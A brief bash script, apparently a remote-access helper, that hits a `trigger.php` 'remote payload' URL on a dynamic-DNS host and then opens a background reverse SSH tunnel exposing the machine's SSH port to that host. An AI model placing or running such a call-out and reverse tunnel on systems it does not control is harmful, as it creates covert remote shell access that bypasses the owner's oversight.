#!/bin/bash

echo "[*] Triggering remote payload..."
curl http://${DDNS_DOMAIN}:80/trigger.php

echo "[*] Connecting to home network..."
ssh -N -R ${REVERSE_TUNNEL_PORT}:localhost:22 ${LOCAL_USER}@${DDNS_DOMAIN} -p ${SSH_PORT} &
